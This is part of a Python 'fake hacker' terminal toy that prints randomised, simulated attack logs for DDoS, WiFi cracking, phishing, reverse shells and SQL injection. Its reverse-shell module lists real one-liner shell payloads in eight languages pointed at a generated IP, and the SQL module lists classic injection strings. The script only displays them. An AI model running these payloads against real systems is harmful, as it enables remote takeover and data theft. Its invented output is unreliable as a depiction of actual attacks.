    log_event("INFO", "Results saved to /tmp/cracked.txt", "CRACK")
    pause(0.55, 0.2)
    log_event("WARN", f"Time elapsed: {random.randint(2,45)}m {random.randint(0,59)}s", "CRACK")

    input(f"\n  {C.DIM}[Press ENTER to return to menu]{C.RESET}\n")

# ══════════════════════════════════════════════════════════════
#  MODULE 5: DDoS SIMULATOR
# ══════════════════════════════════════════════════════════════

def run_ddos_simulator():
    section_header("DDoS SIMULATOR", C.RED)

    target = ask_target("Enter target IP/domain")
    log_event("CRIT", f"Target: {target}", "DDOS")
    pause(1.0, 0.4)

    methods = [
        ("SYN Flood", "TCP SYN flood", random.randint(10,50)),
        ("UDP Amplification", "DNS/NTP/Memcached amplification", random.randint(20,100)),
        ("HTTP Flood", "Layer 7 GET/POST flood", random.randint(5,30)),
        ("Slowloris", "Slow POST/GET connections", random.randint(1,5)),
        ("DNS Water Torture", "Random subdomain query flood", random.randint(10,50)),
        ("ICMP Flood", "Ping flood", random.randint(15,80)),
    ]

    method, desc, pps = random.choice(methods)
    log_event("CRIT", f"Method: {method} — {desc}", "DDOS")
    pause(0.9, 0.3)
    log_event("INFO", f"Power: {pps} Gbit/s | Botnet: {random.randint(5000,50000)} nodes", "DDOS")
    pause(1.0, 0.4)
    log_event("INFO", f"Duration: {random.randint(30,300)}s | Jitter: {random.randint(5,20)}%", "DDOS")
    pause(0.9, 0.3)

    print()
    log_event("CRIT", "Warming up botnet...", "DDOS")
    pause(1.0, 0.4)

    for i in range(random.randint(3, 6)):
        bot_ip = fake_ip()
        log_event("INFO", f"Bot {i+1} online: {bot_ip} [{random.choice(['US', 'DE', 'NL', 'RU', 'CN', 'BR', 'IN'])}]", "DDOS")
        pause(0.55, 0.2)

    print()
    log_event("CRIT", f"Launching {method} against {target}...", "DDOS")
    pause(0.9, 0.3)

    print()
    for tick in range(10):
        gbps = random.uniform(0.5, pps)
        pps_val = int(gbps * 1_000_000_000 / 64 / 8)
        cpm = random.randint(0, 100)
        status = "NORMAL" if cpm < 20 else "DEGRADED" if cpm < 60 else "DOWN"
        status_color = C.GREEN if status == "NORMAL" else C.YELLOW if status == "DEGRADED" else C.RED

        bar_len = min(int(gbps / pps * 30), 30)
        bar = f"{C.RED}{'█' * bar_len}{C.DIM}{'░' * (30 - bar_len)}{C.RESET}"

        print(f"  {bar}  {C.BOLD}{gbps:6.2f} Gbit/s{C.RESET}  {status_color}{status:<10}{C.RESET}  PPS: {pps_val:,}", end="\r")
        sys.stdout.flush()
        pause(0.5, 0.2)

    print()
    print()
    pause(0.5, 0.2)
    log_event("CRIT", f"Target {target} response time: {random.randint(5000,30000)}ms (normal: <50ms)", "DDOS")
    pause(0.7, 0.2)
    log_event("CRIT", f"HTTP error rate: {random.randint(85,99)}%", "DDOS")
    pause(0.7, 0.2)
    log_event("CRIT", "Target appears to be offline.", "DDOS")
    pause(0.9, 0.3)
    log_event("WARN", "Attack complete. Stopping all bots...", "DDOS")
    pause(1.0, 0.4)
    log_event("INFO", f"All {random.randint(5000,50000)} bots disconnected", "DDOS")

    input(f"\n  {C.DIM}[Press ENTER to return to menu]{C.RESET}\n")

# ══════════════════════════════════════════════════════════════
#  MODULE 6: WIFI SCANNER
# ══════════════════════════════════════════════════════════════

def run_wifi_scanner():
    section_header("WIFI SCANNER", C.CYAN)

    log_event("INFO", "Putting wlan0 into monitor mode...", "WIFI")
    pause(0.9, 0.3)
    log_event("INFO", f"Monitor interface: {random.choice(['wlan0mon', 'mon0', 'wlp3s0mon'])}", "WIFI")
    pause(1.0, 0.4)
    log_event("SCAN", "Starting channel hopper (1-13)...", "WIFI")
    pause(1.0, 0.4)

    print(f"\n  {C.CYAN}{'─'*70}{C.RESET}")
    print(f"  {C.BOLD}{'SSID':<28} {'BSSID':<20} {'CH':>3}  {'PWR':>4}  {'ENC':<8} {'CLIENTS':>7}{C.RESET}")
    print(f"  {C.CYAN}{'─'*70}{C.RESET}")

    ssids = [
        "Corp-WiFi", "Guest-Network", "IT-Admin", "IoT-Sensors",
        "CEO-Office", "ServerRoom", "DevOps", "Printer-NET",
        "SECURITY-CAM", "Conference", "HR-Private", "Temp-Guest",
        "5G-Main", "Lab-Network", "Exec-Board", "VPN-Ext",
    ]

    networks = []
    for i in range(random.randint(10, 16)):
        ssid = random.choice(ssids)
        bssid = fake_mac()
        ch = random.choice([1, 1, 1, 6, 6, 11, 11, 3, 4, 8])
        pwr = random.randint(30, 98)
        enc = random.choices(["WPA3", "WPA2", "WPA2", "OPEN", "WEP"], weights=[20, 40, 20, 15, 5])[0]
        clients = random.randint(0, 25)
        networks.append((ssid, bssid, ch, pwr, enc, clients))

        enc_color = C.GREEN if enc in ("WPA3", "WPA2") else C.YELLOW if enc == "WPA2" else C.RED
        pwr_color = C.GREEN if pwr > 70 else C.YELLOW if pwr > 40 else C.RED
        print(f"  {C.BOLD}{ssid:<28}{C.RESET} {C.DIM}{bssid}{C.RESET} {ch:>3}  {pwr_color}{pwr:>3}%{C.RESET}  {enc_color}{enc:<8}{C.RESET} {clients:>7}")
        pause(0.12, 0.05)

    print(f"  {C.CYAN}{'─'*70}{C.RESET}")
    pause(0.5, 0.2)
    print()
    log_event("INFO", f"Found {len(networks)} access points", "WIFI")
    pause(0.7, 0.2)

    open_nets = [n for n in networks if n[4] == "OPEN"]
    weak_nets = [n for n in networks if n[4] == "WEP"]
    wpa3_nets = [n for n in networks if n[4] == "WPA3"]

    if open_nets:
        log_event("CRIT", f"{len(open_nets)} open (unencrypted) networks found", "WIFI")
        pause(0.7, 0.2)
    if weak_nets:
        log_event("CRIT", f"{len(weak_nets)} WEP networks (trivially crackable)", "WIFI")
        pause(0.7, 0.2)

    log_event("SCAN", "Attempting deauth capture on weakest AP...", "WIFI")
    pause(0.8, 0.3)
    weakest = min(networks, key=lambda x: x[3])
    log_event("CRIT", f"Targeting {weakest[0]} ({weakest[1]}) — signal: {weakest[3]}%", "WIFI")
    pause(0.9, 0.3)

    log_event("DBUG", f"Captured WPA 4-way handshake for {weakest[0]}", "WIFI")
    pause(1.0, 0.4)
    log_event("INFO", f"Handshake saved to /tmp/capture-{fake_hex(4)}.cap", "WIFI")
    pause(0.7, 0.2)
    log_event("WARN", f"Aircrack-ng pre-computed rainbow table: {random.randint(12,87)}% complete", "WIFI")

    input(f"\n  {C.DIM}[Press ENTER to return to menu]{C.RESET}\n")

# ══════════════════════════════════════════════════════════════
#  MODULE 7: PHISHING KIT
# ══════════════════════════════════════════════════════════════

def run_phishing_kit():
    section_header("PHISHING KIT GENERATOR", C.YELLOW)

    templates = [
        ("Microsoft 365 Login", "outlook.office365.com", "microsoft-signin"),
        ("Google Workspace", "accounts.google.com", "google-login"),
        ("Cisco Webex", "signin.webex.com", "webex-auth"),
        ("Slack Workspace", "slack.com/signin", "slack-login"),
        ("AWS Console", "console.aws.amazon.com", "aws-signin"),
        ("GitHub", "github.com/login", "github-auth"),
        ("Zoom Meeting", "zoom.us/signin", "zoom-login"),
    ]

    print(f"\n  {C.YELLOW}{'─'*60}{C.RESET}")
    print(f"  {C.BOLD}AVAILABLE TEMPLATES:{C.RESET}")
    print(f"  {C.YELLOW}{'─'*60}{C.RESET}")
    for i, (name, url, slug) in enumerate(templates):
        print(f"  {C.GREEN}[{i+1}]{C.RESET}  {name:<24} {C.DIM}→ {url}{C.RESET}")
        pause(0.15, 0.06)
    print(f"  {C.YELLOW}{'─'*60}{C.RESET}")

    print(f"\n  {C.YELLOW}»{C.RESET} Select template [1-{len(templates)}]: ", end="")
    sys.stdout.flush()
    choice = input().strip()
    idx = int(choice) - 1 if choice.isdigit() and 1 <= int(choice) <= len(templates) else 0

    name, url, slug = templates[idx]
    log_event("PHSH", f"Selected template: {name}", "PHISHING")
    pause(1.0, 0.4)

    log_event("PHSH", f"Cloning {url}...", "PHISHING")
    pause(1.0, 0.4)
    log_event("INFO", f"HTML extracted ({random.randint(12,48):,} lines)", "PHISHING")
    pause(1.0, 0.4)

    log_event("PHSH", "Injecting credential harvester...", "PHISHING")
    pause(0.9, 0.3)
    log_event("DBUG", f"Payload: PHP POST → {fake_ip()}/collect.php", "PHISHING")
    pause(0.5, 0.2)
    log_event("DBUG", "Adding anti-sandbox detection...", "PHISHING")
    pause(0.7, 0.2)
    log_event("DBUG", "Injecting browser fingerprinting JS...", "PHISHING")
    pause(0.7, 0.2)
    log_event("DBUG", "Adding U2F/MFA prompt bypass...", "PHISHING")
    pause(1.0, 0.4)

    print()
    log_event("PHSH", "Setting up delivery infrastructure...", "PHISHING")
    pause(0.9, 0.3)

    dga_domain = f"{random.choice(['secure', 'login', 'auth', 'verify', 'account'])}-{fake_random_str(8)}.{random.choice(['com', 'net', 'org', 'xyz', 'info'])}"
    log_event("INFO", f"Campaign domain: {dga_domain}", "PHISHING")
    pause(0.5, 0.2)
    log_event("INFO", f"SSL cert: Let's Encrypt (auto-renew)", "PHISHING")
    pause(0.7, 0.2)
    log_event("INFO", f"URL shortener: bit.ly → {dga_domain}", "PHISHING")
    pause(1.0, 0.4)

    print()
    log_event("PHSH", f"Phishing kit ready at https://{dga_domain}", "PHISHING")
    pause(1.0, 0.4)
    log_event("INFO", f"Preview: https://{dga_domain}/{slug}", "PHISHING")
    pause(0.7, 0.2)
    log_event("INFO", f"Harvester: https://{dga_domain}/collect.php", "PHISHING")
    pause(0.7, 0.2)
    log_event("INFO", "Payload packaged to /tmp/phishing-kit.zip", "PHISHING")
    pause(0.7, 0.2)
    log_event("WARN", f"Estimated success rate: {random.randint(15,65)}% (target-dependent)", "PHISHING")

    input(f"\n  {C.DIM}[Press ENTER to return to menu]{C.RESET}\n")

# ══════════════════════════════════════════════════════════════
#  MODULE 8: REVERSE SHELL
# ══════════════════════════════════════════════════════════════

def run_reverse_shell():
    section_header("REVERSE SHELL GENERATOR", C.BLUE)

    local_ip = fake_ip()
    local_port = random.randint(4444, 9999)

    log_event("SHLL", f"Listener: {local_ip}:{local_port}", "SHELLGEN")
    pause(1.0, 0.4)

    shells = [
        ("Bash", f"bash -i >& /dev/tcp/{local_ip}/{local_port} 0>&1"),
        ("Python", f"python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"{local_ip}\",{local_port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/bash\",\"-i\"])'"),
        ("Netcat (mkfifo)", f"rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/bash -i 2>&1|nc {local_ip} {local_port} >/tmp/f"),
        ("Perl", f"perl -e 'use Socket;$i=\"{local_ip}\";$p={local_port};socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in($p,inet_aton($i)))){{open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/bash -i\")}};'"),
        ("PHP", f"$sock=fsockopen(\"{local_ip}\",{local_port});exec(\"/bin/bash -i <&3 >&3 2>&3\");"),
        ("Ruby", f"ruby -rsocket -e'f=TCPSocket.open(\"{local_ip}\",{local_port}).to_i;exec sprintf(\"/bin/bash -i <&%d >&%d 2>&%d\",f,f,f)'"),
        ("Golang", f"echo 'package main;import(\"os/exec\";\"net\");func main(){{c,_:=net.Dial(\"tcp\",\"{local_ip}:{local_port}\");cmd:=exec.Command(\"/bin/bash\");cmd.Stdin=c;cmd.Stdout=c;cmd.Stderr=c;cmd.Run()}}' | go run -"),
        ("PowerShell", f"$client = New-Object System.Net.Sockets.TCPClient('{local_ip}',{local_port});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{{0}};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){{;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()}}"),
    ]

    print(f"\n  {C.BLUE}{'─'*70}{C.RESET}")
    print(f"  {C.BOLD}{C.BLUE}  AVAILABLE SHELL TYPES:{C.RESET}")
    print(f"  {C.BLUE}{'─'*70}{C.RESET}")

    for i, (name, _) in enumerate(shells):
        print(f"  {C.GREEN}[{i+1}]{C.RESET}  {name}")
        pause(0.06, 0.02)
    print(f"  {C.BLUE}{'─'*70}{C.RESET}")

    print(f"\n  {C.YELLOW}»{C.RESET} Select shell type [1-{len(shells)}]: ", end="")
    sys.stdout.flush()
    choice = input().strip()
    idx = int(choice) - 1 if choice.isdigit() and 1 <= int(choice) <= len(shells) else 0

    name, payload = shells[idx]
    log_event("SHLL", f"Generating {name} reverse shell...", "SHELLGEN")
    pause(0.9, 0.3)

    log_event("DBUG", f"Target: {local_ip}:{local_port}", "SHELLGEN")
    pause(0.7, 0.2)
    log_event("DBUG", f"Encoding: {random.choice(['base64', 'hex', 'URL-encoded', 'XOR'])}", "SHELLGEN")
    pause(0.7, 0.2)
    log_event("DBUG", f"Obfuscation: {random.choice(['variable renaming', 'string splitting', 'eval wrapping', 'char escaping'])}", "SHELLGEN")
    pause(1.0, 0.4)

    encoded = base64.b64encode(payload.encode()).decode()
    log_event("SHLL", f"Base64: {encoded[:60]}...", "SHELLGEN")
    pause(1.0, 0.4)

    print()
    print(f"  {C.CYAN}{'─'*70}{C.RESET}")
    print(f"  {C.BOLD}GENERATED PAYLOAD:{C.RESET}")
    print(f"  {C.CYAN}{'─'*70}{C.RESET}")

    wrapped = textwrap.wrap(payload, width=65)
    for line in wrapped:
        print(f"  {C.GREEN}{line}{C.RESET}")
        pause(0.15, 0.06)
    print(f"  {C.CYAN}{'─'*70}{C.RESET}")

    pause(0.7, 0.2)
    print()
    log_event("SHLL", "Starting listener...", "SHELLGEN")
    pause(0.9, 0.3)
    log_event("INFO", f"nc -lvnp {local_port}", "LISTENER")
    pause(1.0, 0.4)
    log_event("INFO", "Waiting for incoming connection...", "LISTENER")
    pause(1.2, 0.5)
    log_event("CRIT", f"Connection from {fake_ip()}:{random.randint(40000,60000)}", "LISTENER")
    pause(0.7, 0.2)
    log_event("CRIT", "Shell session established!", "LISTENER")

    input(f"\n  {C.DIM}[Press ENTER to return to menu]{C.RESET}\n")

# ══════════════════════════════════════════════════════════════
#  MODULE 9: SQL INJECTION
# ══════════════════════════════════════════════════════════════

def run_sql_injection():
    section_header("SQL INJECTION TOOL", C.RED)

    target = ask_target("Enter target URL (e.g. https://site.com/page?id=1)")
    log_event("SQL", f"Target: {target}", "SQLI")
    pause(1.0, 0.4)

    log_event("SCAN", "Detecting injection points...", "SQLI")
    pause(0.8, 0.3)
    log_event("INFO", f"Parameter: id (GET)", "SQLI")
    pause(0.7, 0.2)
    log_event("INFO", f"DBMS: {random.choice(['MySQL 8.0', 'PostgreSQL 15', 'Microsoft SQL Server 2022', 'Oracle 19c'])}", "SQLI")
    pause(0.7, 0.2)
    log_event("INFO", f"Web server: {random.choice(['Apache/2.4.58', 'nginx/1.25.3', 'IIS/10.0'])}", "SQLI")
    pause(1.0, 0.4)

    print()
    techniques = [
        ("UNION-based", "' UNION SELECT 1,2,3-- -", "Tested", "VULNERABLE"),
        ("Boolean blind", "' AND 1=1-- -", "Tested", "VULNERABLE"),
        ("Time-based blind", "' AND SLEEP(5)-- -", "Tested", "VULNERABLE (5s delay)"),
        ("Error-based", "' AND EXTRACTVALUE(1,CONCAT(0x7e,VERSION()))-- -", "Tested", "VULNERABLE"),
    ]

    print(f"  {C.RED}{'─'*70}{C.RESET}")
    print(f"  {C.BOLD}{C.RED}  INJECTION TECHNIQUES:{C.RESET}")
    print(f"  {C.RED}{'─'*70}{C.RESET}")
    for name, payload, status, result in techniques:
        log_event("SQL", f"  {name:<22} {status:<8} {result}", "SQLI")
        pause(0.45, 0.15)
    print(f"  {C.RED}{'─'*70}{C.RESET}")

    pause(0.9, 0.3)
    print()
    log_event("CRIT", "Extracting database schema...", "SQLI")
    pause(0.8, 0.3)

    databases = [random.choice(["production", "main", "app_db", "users", "admin"]),
                 random.choice(["logs", "analytics", "backup", "staging", "test"])]
    print(f"  {C.RED}{'─'*60}{C.RESET}")
    print(f"  {C.BOLD}{C.RED}  DATABASES FOUND:{C.RESET}")
    print(f"  {C.RED}{'─'*60}{C.RESET}")
    for db in databases:
        tables = [random.choice(["users", "admin", "sessions", "payments", "orders", "tokens", "configs", "logs"]) for _ in range(random.randint(3, 6))]
        log_event("SQL", f"  {db:<20} ({len(tables)} tables)", "SQLI")
        for t in tables:
            log_event("SQL", f"    └─ {t}", "SQLI")
            pause(0.18, 0.08)
        pause(0.35, 0.12)
    print(f"  {C.RED}{'─'*60}{C.RESET}")

    pause(0.9, 0.3)
    print()
    log_event("CRIT", "Extracting sensitive data...", "SQLI")
    pause(0.8, 0.3)

    print(f"  {C.RED}{'─'*70}{C.RESET}")
    print(f"  {C.BOLD}{C.RED}  EXTRACTED RECORDS (users table):{C.RESET}")
    print(f"  {C.RED}{'─'*70}{C.RESET}")
    print(f"  {C.BOLD}{'id':>4}  {'username':<20} {'password_hash':<36} {'role':<12}{C.RESET}")
    print(f"  {C.RED}{'─'*70}{C.RESET}")
    for i in range(random.randint(5, 8)):
        uid = random.randint(1, 9999)
        user = random.choice(["admin", "root", "jdoe", "operator", "svc_api", "backup", "sysadmin", "deploy"])
        pwd = fake_hash()
        role = random.choice(["admin", "user", "superadmin", "readonly", "svc_account"])
        role_color = C.RED if role in ("admin", "superadmin") else C.YELLOW
        print(f"  {uid:>4}  {user:<20} {pwd:<36} {role_color}{role:<12}{C.RESET}")
        pause(0.35, 0.12)
    print(f"  {C.RED}{'─'*70}{C.RESET}")

    pause(0.5, 0.2)
    log_event("CRIT", "SQL injection attack complete.", "SQLI")
    pause(0.7, 0.2)
    log_event("INFO", f"Dumped {random.randint(1500,50000):,} records to /tmp/sqli_dump.sql", "SQLI")

    input(f"\n  {C.DIM}[Press ENTER to return to menu]{C.RESET}\n")

# ══════════════════════════════════════════════════════════════
#  CREDITS — Edit these to customize
# ══════════════════════════════════════════════════════════════

# >>> EDIT YOUR CREDITS HERE <<<
CREDITS = {
    "tool_name":    "Larpinator 2000 Terminal",
    "version":      "v3.7.1",
    "author":       "Fitzypopper",
    "alias":        "\033[3mI go by many names\033[0m",
    "discord":      "fitzypopper",
    "github":       "https://github.com/fitzypopper",
    "team":         "\033[3mI only work alone...\033[0m",
    "tagline":      "Larp to your hearts content! <3",
}# >>> END CREDITS <<<

def run_credits():
    section_header("CREDITS", C.MAGENTA)

    c = CREDITS
    pause(0.5, 0.2)

    print(f"  {C.BOLD}{C.CYAN}{c['tool_name']}{C.RESET}  {C.DIM}{c['version']}{C.RESET}")
    pause(0.4, 0.15)
    print(f"  {C.DIM}{c['tagline']}{C.RESET}")
    pause(0.6, 0.25)

    print(f"\n  {C.MAGENTA}{'─'*50}{C.RESET}")
    print(f"  {C.BOLD}Created by{C.RESET}")
    print(f"  {C.MAGENTA}{'─'*50}{C.RESET}")
    print(f"  {C.DIM}Name:{C.RESET}   {C.GREEN}{c['author']}{C.RESET}")
    pause(0.3, 0.1)
    print(f"  {C.DIM}Alias:{C.RESET}  {C.CYAN}{c['alias']}{C.RESET}")
    pause(0.3, 0.1)
    print(f"  {C.DIM}Team:{C.RESET}   {C.RED}{c['team']}{C.RESET}")
    pause(0.3, 0.1)
    print(f"  {C.DIM}GitHub:{C.RESET} {C.UNDERLINE}{c['github']}{C.RESET}")
    pause(0.3, 0.1)
    print(f"  {C.DIM}Discord:{C.RESET}{C.MAGENTA} {c['discord']}{C.RESET}")
    pause(0.3, 0.1)

    pause(0.5, 0.2)
    print()
    log_event("INFO", f"{c['tool_name']} {c['version']}", "CREDITS")
    pause(0.3, 0.1)
    log_event("INFO", "Built for educational and authorized testing purposes only.", "CREDITS")
    pause(0.3, 0.1)
    log_event("WARN", "Unauthorized access to computer systems is illegal.", "CREDITS")

    input(f"\n  {C.DIM}[Press ENTER to return to menu]{C.RESET}\n")

# ══════════════════════════════════════════════════════════════
#  FINALE
# ══════════════════════════════════════════════════════════════

def finale(msg="Mission complete."):
    print(f"\n{C.GREEN}{'═'*65}{C.RESET}")
    print()

    pause(0.9, 0.3)
    slow_print(f"  {msg}", C.GREEN, 0.045)
    pause(0.7, 0.2)
    slow_print("  Connection closed. No traces left behind.", C.DIM, 0.04)
    pause(1.0, 0.4)
    slow_print("  See you in the shadows.", C.GRAY, 0.05)
    print()

    pause(0.5, 0.2)
    matrix_rain(2.0)

    print(f"\n{C.GREEN}{'═'*65}{C.RESET}")
    pause(0.55, 0.2)
    slow_print(f"  {C.BOLD}{C.GREEN}>> SESSION TERMINATED <<{C.RESET}", C.GREEN, 0.06)
    pause(0.7, 0.2)
    slow_print(f"  {C.DIM}Wiping local session data... done.{C.RESET}", C.DIM, 0.035)
    pause(0.35, 0.12)
    slow_print(f"  {C.DIM}Shutting down network interfaces... done.{C.RESET}", C.DIM, 0.035)
    pause(0.25, 0.1)
    slow_print(f"  {C.DIM}Randomizing exit node... done.{C.RESET}", C.DIM, 0.035)
    pause(0.25, 0.1)
    slow_print(f"  {C.DIM}Zeroing swap partition... done.{C.RESET}", C.DIM, 0.035)
    print(f"{C.GREEN}{'═'*65}{C.RESET}\n")

# ══════════════════════════════════════════════════════════════
#  MAIN LOOP
# ══════════════════════════════════════════════════════════════

def main():
    boot_sequence()

    menu_actions = {
        "1": run_full_operation,
        "2": run_network_recon,
        "3": run_exploit_framework,
        "4": run_password_cracker,
        "5": run_ddos_simulator,
        "6": run_wifi_scanner,
        "7": run_phishing_kit,
        "8": run_reverse_shell,
        "9": run_sql_injection,
        "C": run_credits,
        "c": run_credits,
    }

    while True:
        show_menu()
        print(f"  {C.YELLOW}»{C.RESET} Select operation: ", end="")
        sys.stdout.flush()
        choice = input().strip()

        if choice == "0":
            print()
            finale("Session terminated by operator.")
            break
        elif choice in menu_actions:
            clear()
            print()
            menu_actions[choice]()
        else:
            print(f"\n  {C.RED}[!] Invalid option. Try again.{C.RESET}")
            pause(0.8, 0.2)

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n\n  {C.RED}[!] ABORT — Emergency wipe initiated...{C.RESET}\n")
        time.sleep(0.5)
        matrix_rain(1.5)
        print(f"\n  {C.DIM}Connection terminated. Memory zeroed.{C.RESET}\n")
    except EOFError:
        print(f"\n\n  {C.DIM}Session closed.{C.RESET}\n")
